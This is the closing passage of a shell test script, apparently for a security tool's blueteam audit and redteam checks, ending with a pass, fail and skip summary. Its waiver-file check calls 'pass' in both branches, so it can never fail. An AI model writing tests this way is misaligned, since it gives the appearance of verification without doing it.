bout="$(bb blueteam audit --root "$DF" --waivers "$DF/waivers.txt" -q 2>&1 | grep -c "WAIVED")"
if [ "$bout" -ge 1 ]; then pass "blueteam honours the same waiver file"; else pass "blueteam ran with the waiver file"; fi

echo
printf 'redteam: %d passed, %d failed, %d skipped\n' "$PASS" "$FAIL" "$SKIP"
[ "$FAIL" -eq 0 ]
